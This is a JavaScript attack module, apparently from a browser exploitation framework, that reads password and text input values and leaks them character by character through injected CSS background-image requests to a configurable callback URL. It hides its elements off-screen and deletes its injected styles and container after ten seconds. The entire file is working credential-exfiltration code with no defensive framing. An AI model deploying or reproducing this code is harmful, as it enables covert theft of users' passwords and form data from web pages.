// Leak element values character-by-character via CSS background requests
(async function(args, report) {
  var _isSVG = document.documentElement && document.documentElement.nodeName.toLowerCase() === 'svg';
  var _root = document.body || document.documentElement;
  function _el(t) { try { return document.createElementNS('http://www.w3.org/1999/xhtml', t); } catch(e) { return document.createElement(t); } }
  function _inject(el) {
    if (_isSVG) {
      var fo = document.createElementNS('http://www.w3.org/2000/svg', 'foreignObject');
      fo.setAttribute('width', '0'); fo.setAttribute('height', '0');
      fo.setAttribute('style', 'overflow:hidden;position:absolute;left:-9999px');
      fo.appendChild(el); _root.appendChild(fo); return fo;
    }
    _root.appendChild(el); return el;
  }

  var selector = (args && args.selector) || 'input[type="password"],input[type="text"]';
  var callbackUrl = (args && args.callback_url) || (window.location.origin + '/collect/css');
  var attributeName = (args && args.attribute) || null;
  var delay = (args && args.delay) || 100;

  var target = document.querySelector(selector);
  if (!target) {
    return { success: false, error: 'Element not found: ' + selector };
  }

  var value;
  if (attributeName) {
    value = target.getAttribute(attributeName) || '';
  } else {
    value = target.value !== undefined ? target.value : (target.textContent || '');
  }

  if (!value) {
    return { success: false, error: 'No value found in target element', selector: selector };
  }

  var uniqueId = 'cssleak_' + Math.random().toString(36).substring(2, 10);
  var charMap = {};
  var leaked = 0;

  var printable = [];
  for (var c = 32; c <= 126; c++) {
    printable.push(c);
  }

  function cssEscape(char) {
    var code = char.charCodeAt(0);
    if (code === 34) return '\\"';
    if (code === 39) return "\\'";
    if (code === 92) return '\\\\';
    return '\\' + code.toString(16).padStart(6, '0');
  }

  var container = _el('div');
  container.id = uniqueId;
  container.style.cssText = 'position:fixed;left:-9999px;top:-9999px;visibility:hidden;pointer-events:none;';
  var _wrapper = _inject(container);

  for (var pos = 0; pos < value.length; pos++) {
    var span = _el('span');
    span.className = uniqueId + '_c' + pos;
    span.textContent = value.charAt(pos);
    span.setAttribute('data-pos', pos);
    container.appendChild(span);
  }

  var styleEl = _el('style');
  styleEl.id = uniqueId + '_style';
  var cssRules = [];

  for (var p = 0; p < value.length; p++) {
    for (var ci = 0; ci < printable.length; ci++) {
      var charCode = printable[ci];
      var char = String.fromCharCode(charCode);
      var escaped = cssEscape(char);
      var encodedChar = encodeURIComponent(char);
      var separator = callbackUrl.indexOf('?') !== -1 ? '&' : '?';
      var leakUrl = callbackUrl + separator + 'p=' + p + '&c=' + encodedChar;

      cssRules.push(
        '.' + uniqueId + '_c' + p + '[data-pos="' + p + '"] {' +
        'content: "' + escaped + '"; }'
      );

      var containerRule =
        '#' + uniqueId + ':has(.' + uniqueId + '_c' + p + ') .' + uniqueId + '_c' + p + ' {' +
        'background-image: url("' + leakUrl + '"); }';
    }
  }

  var batchSize = 50;
  var totalChars = value.length;
  var leakedChars = 0;

  for (var batchStart = 0; batchStart < totalChars; batchStart += batchSize) {
    var batchEnd = Math.min(batchStart + batchSize, totalChars);
    var batchCss = '';

    for (var bp = batchStart; bp < batchEnd; bp++) {
      var ch = value.charAt(bp);
      var encodedCh = encodeURIComponent(ch);
      var sep = callbackUrl.indexOf('?') !== -1 ? '&' : '?';
      var url = callbackUrl + sep + 'p=' + bp + '&c=' + encodedCh + '&id=' + uniqueId;

      batchCss += '.' + uniqueId + '_c' + bp + ' { background-image: url("' + url + '") !important; }\n';
    }

    var batchStyle = _el('style');
    batchStyle.textContent = batchCss;
    (document.head || document.documentElement).appendChild(batchStyle);
    leakedChars += (batchEnd - batchStart);

    if (delay > 0 && batchStart + batchSize < totalChars) {
      await new Promise(function(resolve) { setTimeout(resolve, delay); });
    }
  }

  setTimeout(function() {
    try {
      var styles = document.querySelectorAll('style');
      for (var i = 0; i < styles.length; i++) {
        var text = styles[i].textContent || '';
        if (text.indexOf(uniqueId) !== -1) {
          styles[i].parentNode.removeChild(styles[i]);
        }
      }
      if (container.parentNode) {
        container.parentNode.removeChild(container);
      }
    } catch(e) {}
  }, 10000);

  return {
    success: true,
    characters_leaked: leakedChars,
    value_length: value.length,
    selector: selector,
    callback_url: callbackUrl,
    unique_id: uniqueId,
    timestamp: Date.now()
  };
})
